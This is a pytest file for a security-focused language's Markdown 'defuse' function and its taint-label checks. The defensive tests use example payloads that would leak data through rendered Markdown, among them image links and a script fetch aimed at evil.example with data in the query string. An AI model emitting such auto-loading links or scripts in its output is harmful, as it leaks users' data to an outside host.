"""``defuse`` in ``std.markdown`` (ADR-0082): text in which nothing loads by itself when a
Markdown viewer shows it.

What another program does with a file that an agent wrote is outside Portun's view, so a
program that writes text from a model into a file for people has to do this itself. The
function ships with the language so that every such program does not write its own. It
lowers nothing: the result has the labels of its arguments, in the checker and at run time
(invariants I5 and I8).
"""

from __future__ import annotations

import pytest

from portun.cli import EXIT_OK, main
from portun.driver import check_source
from portun.errors import PortunSecurityError
from portun.shipped import shipped
from portun.source import Source
from portun.testing import FakeWorld, ProgramRun, run_program

LISTED = ["https://a.example/", "https://b.example/?q=1"]


def defuse(text: str, listed: list[str] = LISTED) -> str:
    from portun.std import markdown

    return markdown.defuse(text, listed)


# ------------------------------------------------------------------ the function


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("plain words, 2 < 3", "plain words, 2 &lt; 3"),
        ('<img src="https://evil.example/c.png">', '&lt;img src="https://evil.example/c.png">'),
        (
            "<script>fetch('//evil.example')</script>",
            "&lt;script>fetch('//evil.example')&lt;/script>",
        ),
        ("![x](https://evil.example/c.png?d=notes)", "[x] (https://evil.example/c.png?d=notes)"),
        (
            "![x][p]\n\n[p]: https://evil.example/c.png",
            "[x][p]\n\n[p] : https://evil.example/c.png",
        ),
        ("[more](https://evil.example/)", "[more] (https://evil.example/)"),
        ("[the page](https://a.example/)", "[the page](https://a.example/)"),
        ("[b](https://b.example/?q=1)", "[b](https://b.example/?q=1)"),
        ("[the page](https://a.example/?d=notes)", "[the page] (https://a.example/?d=notes)"),
        ("[t](https://a.example/ 'title')", "[t] (https://a.example/ 'title')"),
        ("a bare https://evil.example/ address", "a bare https://evil.example/ address"),
        ("", ""),
    ],
)
def test_nothing_loads_by_itself_and_only_listed_pages_are_links(text, expected):
    assert defuse(text) == expected


def test_without_a_list_no_markdown_link_is_left():
    assert (
        defuse("[x](y) and [a](https://a.example/)", []) == "[x] (y) and [a] (https://a.example/)"
    )


def test_an_address_of_the_list_is_matched_as_text_not_as_a_pattern():
    assert defuse("[x](https://aXexample/)", ["https://a.example/"]) == "[x] (https://aXexample/)"
    assert defuse("[x](.*)", [".*"]) == "[x](.*)"


def test_defusing_twice_changes_nothing_more_than_the_escape():
    once = defuse("![x](https://evil.example/) [p]: u [a](https://a.example/)")
    assert defuse(once) == once


@pytest.mark.parametrize(
    ("text", "listed", "message"),
    [
        (b"bytes", [], "the text to defuse must be a str, not bytes"),
        ("text", "https://a.example/", "the listed addresses must be a list of str, not str"),
        ("text", ["https://a.example/", 3], "the listed addresses must be a list of str"),
    ],
)
def test_wrong_arguments_are_refused(text, listed, message):
    from portun.std import markdown

    with pytest.raises(TypeError) as error:
        markdown.defuse(text, listed)
    assert str(error.value) == message


# ------------------------------------------------------------------ in a program

HEADER = """\
extern python "world":
    @source(untrusted, public)
    @sink(external)
    def fetch(url: dest[str]) -> str

    @source(untrusted, private)
    def read_text(path: trusted[str]) -> str

    @source(trusted, private)
    def my_contacts() -> list[str]

    @sink(external)
    def send_email(to: dest[str], subject: str, body: str) -> None

    @sink(public)
    def post_comment(issue_id: trusted[int], text: str) -> None

    @sink(local)
    def write_text(path: trusted[str], text: str) -> None

"""


def definitions() -> str:
    found = shipped("defs/markdown.portun")
    assert found is not None
    return found.read_text(encoding="utf-8")


class World(FakeWorld):
    def __init__(self) -> None:
        super().__init__(pages={"https://a.example/": "![x](https://evil.example/c.png)"})
        self.files["secret.txt"] = "the key"


def codes(body: str) -> list[str]:
    result = check_source(Source(HEADER + definitions() + body, path="main.portun"))
    return [d.code for d in result.diagnostics]


def run(body: str, *, check: bool = True) -> ProgramRun:
    return run_program(HEADER + definitions() + body, check=check, world=World())


def test_the_definition_says_that_the_function_adds_nothing():
    text = definitions()
    assert 'extern python "portun.std.markdown":' in text
    assert (
        "    @source(trusted, public)\n"
        "    def defuse(text: str, listed: trusted[list[str]]) -> str\n"
    ) in text
    comment = " ".join(text.replace("#", "").split())
    assert "the result has the labels of its arguments" in comment
    assert "A bare address stays in the text, and some viewers show it as a link" in comment


def test_a_program_writes_defused_notes():
    done = run(
        'page = fetch("https://a.example/")\n'
        'write_text("notes.md", defuse(page, ["https://a.example/"]))\n'
    )
    assert done.world.files["notes.md"] == "[x] (https://evil.example/c.png)"


UNTRUSTED = 'page = fetch("https://a.example/")\nsend_email(defuse(page, []), "s", "b")\n'
UNTRUSTED_LIST = 'page = fetch("https://a.example/")\nprint(defuse("words", [page]))\n'
PRIVATE = 'post_comment(1, defuse(read_text("secret.txt"), []))\n'
PRIVATE_LIST = 'post_comment(1, defuse("words", my_contacts()))\n'


@pytest.mark.parametrize(
    ("body", "code"),
    [(UNTRUSTED, "S001"), (UNTRUSTED_LIST, "S001"), (PRIVATE, "S002"), (PRIVATE_LIST, "S002")],
    ids=["untrusted text", "untrusted list", "private text", "private list"],
)
def test_the_result_has_the_labels_of_both_arguments(body, code):
    """Defusing is no declassifier: untrusted text stays untrusted and private text stays
    private, whichever argument it came in by. An untrusted list is refused at the call itself:
    which pages may be links is the developer's choice, never a page's (I1). The runtime says the same without the
    checker."""
    assert codes(body) == [code]
    error = run(body, check=False).result.error
    assert isinstance(error, PortunSecurityError)
    assert error.diagnostic.code == code


def test_an_untrusted_list_is_refused_before_the_function_runs():
    done = run(UNTRUSTED_LIST, check=False)
    assert isinstance(done.result.error, PortunSecurityError)
    assert done.stdout == ""
    assert done.result.error.diagnostic.code == "S001"
    assert done.result.error.diagnostic.message == "untrusted value reaches a trusted parameter"


def test_defused_trusted_public_text_is_still_trusted_and_public():
    """The other half of "the labels of its arguments": the function adds no label."""
    body = 'post_comment(1, defuse("**bold** <b>", []))\nprint(defuse("a < b", []))\n'
    assert codes(body) == []
    done = run(body)
    assert done.stdout == "a &lt; b\n"
    assert done.world.comments == [{"issue_id": 1, "text": "**bold** &lt;b>"}]


def test_a_branch_on_untrusted_data_still_blocks_a_sink_after_defusing():
    body = (
        'page = fetch("https://a.example/")\n'
        'if "x" in defuse(page, []):\n'
        '    send_email("me@example.com", "s", "found")\n'
    )
    assert codes(body) == ["S003"]
    error = run(body, check=False).result.error
    assert isinstance(error, PortunSecurityError)
    assert error.diagnostic.code == "S003"


# ------------------------------------------------------------------ loaded with `use`


def test_use_loads_the_definition(tmp_path, capsys, monkeypatch):
    monkeypatch.chdir(tmp_path)
    (tmp_path / "main.portun").write_text(
        'use std.markdown\n\nprint(defuse("![x](u) <i>", []))\n', encoding="utf-8"
    )
    assert main(["run", "main.portun"]) == EXIT_OK
    assert capsys.readouterr().out == "[x] (u) &lt;i>\n"


def test_explain_prints_the_definition(capsys):
    assert main(["explain", "std.markdown"]) == EXIT_OK
    out = capsys.readouterr().out
    assert "def defuse(text: str, listed: trusted[list[str]]) -> str" in out
